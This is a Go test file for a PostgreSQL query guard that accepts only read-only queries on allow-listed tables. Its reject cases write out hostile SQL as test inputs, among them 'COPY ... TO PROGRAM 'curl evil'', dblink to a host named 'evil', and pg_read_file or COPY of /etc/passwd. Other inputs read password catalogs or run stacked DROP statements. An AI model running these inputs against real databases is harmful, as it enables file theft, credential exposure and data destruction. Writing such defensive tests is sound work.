package pgquery

import (
	"reflect"
	"strings"
	"testing"

	"github.com/Quinos2003/querylens/internal/core/domain"
)

func newTestGuard() *Guard {
	return NewGuard([]string{"public.transactions", "public.merchants", "public.users", "sales.*"}, "public")
}

func TestRejects(t *testing.T) {
	cases := []struct {
		name string
		sql  string
		code domain.RejectCode
	}{
		{"empty", "", domain.RejectEmpty},
		{"whitespace", "  \n\t ", domain.RejectEmpty},
		{"only comment", "-- nothing here", domain.RejectEmpty},
		{"only semicolons", ";;", domain.RejectEmpty},
		{"garbage", "SELEKT * FROM users", domain.RejectParse},
		{"unterminated string", "SELECT 'abc FROM users", domain.RejectParse},

		{"stacked drop", "SELECT 1; DROP TABLE users", domain.RejectMultiStatement},
		{"stacked select", "SELECT 1; SELECT 2", domain.RejectMultiStatement},
		{"stacked after comment", "SELECT * FROM users /* ; */; DELETE FROM users", domain.RejectMultiStatement},

		{"delete", "DELETE FROM users", domain.RejectStatementType},
		{"update", "UPDATE users SET kyc_tier = 'full'", domain.RejectStatementType},
		{"insert", "INSERT INTO users (id) VALUES (1)", domain.RejectStatementType},
		{"merge", "MERGE INTO users u USING merchants m ON u.id = m.id WHEN MATCHED THEN DELETE", domain.RejectStatementType},
		{"truncate", "TRUNCATE users", domain.RejectStatementType},
		{"drop", "DROP TABLE users", domain.RejectStatementType},
		{"create table as", "CREATE TABLE x AS SELECT * FROM users", domain.RejectStatementType},
		{"alter", "ALTER TABLE users ADD COLUMN x int", domain.RejectStatementType},
		{"grant", "GRANT ALL ON users TO public", domain.RejectStatementType},
		{"copy to program", "COPY users TO PROGRAM 'curl evil'", domain.RejectStatementType},
		{"copy from", "COPY users FROM '/etc/passwd'", domain.RejectStatementType},
		{"set", "SET statement_timeout = 0", domain.RejectStatementType},
		{"set role", "SET ROLE postgres", domain.RejectStatementType},
		{"reset", "RESET ALL", domain.RejectStatementType},
		{"show", "SHOW data_directory", domain.RejectStatementType},
		{"do block", "DO $$ BEGIN DELETE FROM users; END $$", domain.RejectStatementType},
		{"call", "CALL cleanup()", domain.RejectStatementType},
		{"begin", "BEGIN", domain.RejectStatementType},
		{"commit", "COMMIT", domain.RejectStatementType},
		{"explain analyze delete", "EXPLAIN ANALYZE DELETE FROM users", domain.RejectStatementType},
		{"prepare", "PREPARE p AS DELETE FROM users", domain.RejectStatementType},
		{"vacuum", "VACUUM users", domain.RejectStatementType},
		{"listen", "LISTEN ch", domain.RejectStatementType},
		{"lock", "LOCK TABLE users", domain.RejectStatementType},
		{"select into", "SELECT * INTO stolen FROM users", domain.RejectStatementType},
		{"select into temp", "SELECT * INTO TEMP stolen FROM users", domain.RejectStatementType},

		{"delete cte", "WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d", domain.RejectModifyingCTE},
		{"update cte", "WITH u AS (UPDATE users SET id = id RETURNING id) SELECT count(*) FROM u", domain.RejectModifyingCTE},
		{"insert cte", "WITH i AS (INSERT INTO users (id) VALUES (1) RETURNING id) SELECT 1", domain.RejectModifyingCTE},
		{"nested modifying cte", "SELECT * FROM (WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d) x", domain.RejectModifyingCTE},
		{"modifying cte in subquery expr", "SELECT (WITH d AS (DELETE FROM users RETURNING id) SELECT max(id) FROM d)", domain.RejectModifyingCTE},

		{"for update", "SELECT * FROM users FOR UPDATE", domain.RejectLocking},
		{"for share", "SELECT * FROM users FOR SHARE", domain.RejectLocking},
		{"for no key update", "SELECT * FROM users FOR NO KEY UPDATE SKIP LOCKED", domain.RejectLocking},
		{"locking in subquery", "SELECT * FROM (SELECT * FROM users FOR UPDATE) x", domain.RejectLocking},
		{"locking in cte", "WITH x AS (SELECT * FROM users FOR UPDATE) SELECT * FROM x", domain.RejectLocking},

		{"unlisted table", "SELECT * FROM payroll", domain.RejectTable},
		{"unlisted qualified", "SELECT * FROM public.payroll", domain.RejectTable},
		{"unlisted schema", "SELECT * FROM hr.salaries", domain.RejectTable},
		{"unlisted in join", "SELECT * FROM users u JOIN payroll p ON p.user_id = u.id", domain.RejectTable},
		{"unlisted in subquery", "SELECT * FROM users WHERE id IN (SELECT user_id FROM payroll)", domain.RejectTable},
		{"unlisted in exists", "SELECT 1 FROM users WHERE EXISTS (SELECT 1 FROM payroll)", domain.RejectTable},
		{"unlisted in scalar subquery", "SELECT (SELECT max(amount) FROM payroll) FROM users", domain.RejectTable},
		{"unlisted in lateral", "SELECT * FROM users u, LATERAL (SELECT * FROM payroll p WHERE p.uid = u.id) x", domain.RejectTable},
		{"unlisted in union", "SELECT id FROM users UNION SELECT id FROM payroll", domain.RejectTable},
		{"unlisted in except", "SELECT id FROM users EXCEPT SELECT id FROM payroll", domain.RejectTable},
		{"unlisted in cte body", "WITH x AS (SELECT * FROM payroll) SELECT * FROM x", domain.RejectTable},
		{"unlisted in recursive cte", "WITH RECURSIVE r AS (SELECT 1 AS n UNION ALL SELECT n + 1 FROM r JOIN payroll ON true) SELECT * FROM r", domain.RejectTable},
		{"table statement", "TABLE payroll", domain.RejectTable},
		{"only modifier", "SELECT * FROM ONLY payroll", domain.RejectTable},
		{"tablesample", "SELECT * FROM payroll TABLESAMPLE SYSTEM (10)", domain.RejectTable},
		{"quoted mixed case", `SELECT * FROM "Users"`, domain.RejectTable},
		{"quoted schema bypass", `SELECT * FROM "public "."users"`, domain.RejectTable},
		{"cross database", "SELECT * FROM otherdb.public.users", domain.RejectTable},
		{"unqualified catalog table", "SELECT * FROM pg_authid", domain.RejectTable},
		{"unqualified pg_user", "SELECT usename, passwd FROM pg_shadow", domain.RejectTable},
		{"qualified catalog", "SELECT * FROM pg_catalog.pg_roles", domain.RejectTable},
		{"information schema", "SELECT * FROM information_schema.tables", domain.RejectTable},
		{"pg_stat_activity", "SELECT query FROM pg_stat_activity", domain.RejectTable},
		{"cte name used outside its scope", "SELECT * FROM (WITH payroll AS (SELECT 1) SELECT * FROM payroll) a, payroll", domain.RejectTable},
		{"non-recursive cte self reference hits real table", "WITH payroll AS (SELECT * FROM payroll) SELECT * FROM payroll", domain.RejectTable},
		{"later cte not visible to earlier one", "WITH a AS (SELECT * FROM b), b AS (SELECT 1) SELECT * FROM a", domain.RejectTable},
		{"unlisted in values subquery", "SELECT * FROM (VALUES ((SELECT 1 FROM payroll))) v(x)", domain.RejectTable},
		{"unlisted in function arg subquery", "SELECT coalesce((SELECT 1 FROM payroll), 0)", domain.RejectTable},
		{"unlisted in order by", "SELECT id FROM users ORDER BY (SELECT 1 FROM payroll LIMIT 1)", domain.RejectTable},
		{"unlisted in having", "SELECT count(*) FROM users HAVING count(*) > (SELECT count(*) FROM payroll)", domain.RejectTable},
		{"unlisted in window", "SELECT sum(1) OVER (ORDER BY (SELECT 1 FROM payroll)) FROM users", domain.RejectTable},

		{"pg_sleep", "SELECT pg_sleep(100)", domain.RejectFunction},
		{"pg_sleep qualified", "SELECT pg_catalog.pg_sleep(100)", domain.RejectFunction},
		{"pg_sleep uppercase", "SELECT PG_SLEEP(1)", domain.RejectFunction},
		{"pg_sleep quoted", `SELECT "pg_sleep"(1)`, domain.RejectFunction},
		{"pg_sleep_for", "SELECT pg_sleep_for('1 hour')", domain.RejectFunction},
		{"pg_sleep in where", "SELECT * FROM users WHERE pg_sleep(10) IS NULL", domain.RejectFunction},
		{"pg_sleep in from", "SELECT * FROM pg_sleep(10)", domain.RejectFunction},
		{"pg_sleep nested arg", "SELECT coalesce(pg_sleep(1)::text, 'x')", domain.RejectFunction},
		{"pg_read_file", "SELECT pg_read_file('/etc/passwd')", domain.RejectFunction},
		{"pg_read_binary_file", "SELECT pg_read_binary_file('/etc/passwd')", domain.RejectFunction},
		{"pg_ls_dir", "SELECT * FROM pg_ls_dir('.')", domain.RejectFunction},
		{"pg_stat_file", "SELECT pg_stat_file('postgresql.conf')", domain.RejectFunction},
		{"lo_import", "SELECT lo_import('/etc/passwd')", domain.RejectFunction},
		{"lo_export", "SELECT lo_export(1, '/tmp/x')", domain.RejectFunction},
		{"dblink", "SELECT * FROM dblink('host=evil', 'DELETE FROM users') AS t(x int)", domain.RejectFunction},
		{"dblink_exec", "SELECT dblink_exec('DELETE FROM users')", domain.RejectFunction},
		{"terminate backend", "SELECT pg_terminate_backend(1)", domain.RejectFunction},
		{"cancel backend", "SELECT pg_cancel_backend(1)", domain.RejectFunction},
		{"set_config", "SELECT set_config('statement_timeout', '0', false)", domain.RejectFunction},
		{"current_setting", "SELECT current_setting('data_directory')", domain.RejectFunction},
		{"reload conf", "SELECT pg_reload_conf()", domain.RejectFunction},
		{"advisory lock", "SELECT pg_advisory_lock(1)", domain.RejectFunction},
		{"query_to_xml runs arbitrary sql", "SELECT query_to_xml('SELECT * FROM payroll', true, true, '')", domain.RejectFunction},
		{"table_to_xml bypasses allowlist", "SELECT table_to_xml('payroll', true, true, '')", domain.RejectFunction},
		{"nextval", "SELECT nextval('users_id_seq')", domain.RejectFunction},
		{"setval", "SELECT setval('users_id_seq', 1)", domain.RejectFunction},
		{"version leak", "SELECT version()", domain.RejectFunction},
		{"function in lateral", "SELECT * FROM users u, LATERAL pg_sleep(1)", domain.RejectFunction},
		{"function in cte", "WITH x AS (SELECT pg_sleep(1)) SELECT * FROM x", domain.RejectFunction},
		{"function in default schema trick", "SELECT public.pg_sleep(1)", domain.RejectFunction},
	}
	g := newTestGuard()
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, err := g.Validate(tc.sql, 100)
			r, ok := domain.AsReject(err)
			if !ok {
				t.Fatalf("expected reject %s, got err=%v", tc.code, err)
			}
			if r.Code != tc.code {
				t.Fatalf("expected %s, got %s (%s)", tc.code, r.Code, r.Reason)
			}
			if r.Reason == "" {
				t.Fatal("reject reason must be populated for the caller to self-correct")
			}
		})
	}
}

func TestAccepts(t *testing.T) {
	cases := []struct {
		name   string
		sql    string
		tables []string
	}{
		{"simple", "SELECT * FROM users", []string{"public.users"}},
		{"qualified", "SELECT id FROM public.users", []string{"public.users"}},
		{"uppercase keywords and names", "select ID from PUBLIC.USERS", []string{"public.users"}},
		{"join", "SELECT m.name, count(*) FROM transactions t JOIN merchants m ON m.id = t.merchant_id GROUP BY m.name", []string{"public.merchants", "public.transactions"}},
		{"wildcard schema", "SELECT * FROM sales.orders o JOIN sales.items i ON i.order_id = o.id", []string{"sales.items", "sales.orders"}},
		{"cte", "WITH failed AS (SELECT * FROM transactions WHERE status = 'FAILED') SELECT count(*) FROM failed", []string{"public.transactions"}},
		{"cte shadows unlisted name", "WITH payroll AS (SELECT id FROM users) SELECT * FROM payroll", []string{"public.users"}},
		{"later cte sees earlier", "WITH a AS (SELECT id FROM users), b AS (SELECT * FROM a) SELECT * FROM b", []string{"public.users"}},
		{"recursive cte", "WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM r WHERE n < 10) SELECT * FROM r", nil},
		{"union", "SELECT id FROM users UNION ALL SELECT id FROM merchants", []string{"public.merchants", "public.users"}},
		{"subquery", "SELECT * FROM users WHERE id IN (SELECT payer_id FROM transactions)", []string{"public.transactions", "public.users"}},
		{"window", "SELECT id, row_number() OVER (PARTITION BY status ORDER BY created_at) FROM transactions", []string{"public.transactions"}},
		{"safe functions", "SELECT date_trunc('day', created_at), sum(amount_paise), coalesce(max(status), 'x'), now() FROM transactions GROUP BY 1", []string{"public.transactions"}},
		{"no table", "SELECT 1 + 1", nil},
		{"values", "SELECT * FROM (VALUES (1), (2)) v(x)", nil},
		{"generate_series", "SELECT * FROM generate_series(1, 3)", nil},
		{"comments", "/* header */ SELECT id -- trailing\nFROM users", []string{"public.users"}},
		{"trailing semicolon", "SELECT id FROM users;", []string{"public.users"}},
		{"string containing sql", "SELECT 'DROP TABLE users; pg_sleep(1)' AS s", nil},
		{"identifier looks like keyword", `SELECT "delete" FROM users`, []string{"public.users"}},
	}
	g := newTestGuard()
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			v, err := g.Validate(tc.sql, 100)
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
			if len(tc.tables) == 0 && len(v.Tables) == 0 {
				return
			}
			if !reflect.DeepEqual(v.Tables, tc.tables) {
				t.Fatalf("tables = %v, want %v", v.Tables, tc.tables)
			}
		})
	}
}

func TestLimitEnforcement(t *testing.T) {
	cases := []struct {
		name      string
		sql       string
		wantLimit string
		warns     bool
	}{
		{"added when missing", "SELECT * FROM users", "LIMIT 50", true},
		{"kept when smaller", "SELECT * FROM users LIMIT 10", "LIMIT 10", false},
		{"kept when equal", "SELECT * FROM users LIMIT 50", "LIMIT 50", false},
		{"clamped when larger", "SELECT * FROM users LIMIT 100000", "LIMIT 50", true},
		{"limit all", "SELECT * FROM users LIMIT ALL", "LIMIT 50", true},
		{"limit null", "SELECT * FROM users LIMIT NULL", "LIMIT 50", true},
		{"limit expression", "SELECT * FROM users LIMIT (SELECT 1000000)", "LIMIT 50", true},
		{"limit param", "SELECT * FROM users LIMIT 10 + 10000", "LIMIT 50", true},
		{"fetch first", "SELECT * FROM users FETCH FIRST 1000 ROWS ONLY", "LIMIT 50", true},
		{"fetch with ties", "SELECT * FROM users ORDER BY id FETCH FIRST 10 ROWS WITH TIES", "LIMIT 10", true},
		{"union gets outer limit", "SELECT id FROM users UNION SELECT id FROM merchants", "LIMIT 50", true},
		{"inner limit does not count", "SELECT * FROM (SELECT * FROM users LIMIT 5) x", "LIMIT 50", true},
		{"offset preserved", "SELECT * FROM users LIMIT 10 OFFSET 20", "LIMIT 10 OFFSET 20", false},
	}
	g := newTestGuard()
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			v, err := g.Validate(tc.sql, 50)
			if err != nil {
				t.Fatal(err)
			}
			if !strings.HasSuffix(v.SQL, tc.wantLimit) {
				t.Fatalf("sql = %q, want suffix %q", v.SQL, tc.wantLimit)
			}
			if (len(v.Warnings) > 0) != tc.warns {
				t.Fatalf("warnings = %v, want warns=%v", v.Warnings, tc.warns)
			}
			if _, err := g.Validate(v.SQL, 50); err != nil {
				t.Fatalf("rewritten SQL must re-validate: %v", err)
			}
		})
	}
}

func TestRewriteIsStable(t *testing.T) {
	g := newTestGuard()
	first, err := g.Validate("SELECT id FROM users WHERE status = 'x'", 20)
	if err != nil {
		t.Fatal(err)
	}
	second, err := g.Validate(first.SQL, 20)
	if err != nil {
		t.Fatal(err)
	}
	if first.SQL != second.SQL || len(second.Warnings) != 0 {
		t.Fatalf("not idempotent: %q -> %q (%v)", first.SQL, second.SQL, second.Warnings)
	}
}

func TestZeroMaxRowsSkipsLimit(t *testing.T) {
	v, err := newTestGuard().Validate("SELECT * FROM users", 0)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(v.SQL, "LIMIT") {
		t.Fatalf("unexpected LIMIT in %q", v.SQL)
	}
}

func TestAllowsTable(t *testing.T) {
	g := newTestGuard()
	for q, want := range map[string]bool{
		"public.users": true, "sales.anything": true, "public.payroll": false, "salesx.orders": false, "users": false,
	} {
		if got := g.AllowsTable(q); got != want {
			t.Errorf("AllowsTable(%q) = %v, want %v", q, got, want)
		}
	}
}
